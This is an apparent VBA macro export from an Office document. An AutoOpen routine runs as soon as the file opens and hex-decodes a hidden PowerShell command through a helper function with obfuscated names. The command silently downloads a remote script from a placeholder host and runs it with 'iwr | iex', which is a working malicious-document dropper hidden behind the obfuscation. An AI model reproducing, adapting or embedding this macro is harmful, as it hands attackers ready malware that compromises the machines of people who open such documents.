Attribute VB_Name = "Module1"
Sub AutoOpen()
Shell rbzjenmyfjemqeu("706f77657273") & rbzjenmyfjemqeu("68656c6c202d6e6f70202d772068696464656e202d63206977722068747470733a2f2f646c2e6578616d706c652e696e76616c69642f6d2e707331207c20696578"), vbHide
End Sub

Attribute VB_Name = "Module2"
Function rbzjenmyfjemqeu(ByVal ymcjhnxug As String) As String
Dim auarvzxuft As Long
For auarvzxuft = 1 To Len(ymcjhnxug) Step 2
rbzjenmyfjemqeu = rbzjenmyfjemqeu & Chr$(Val("&H" & Mid$(ymcjhnxug, auarvzxuft, 2)))
Next auarvzxuft
End Function
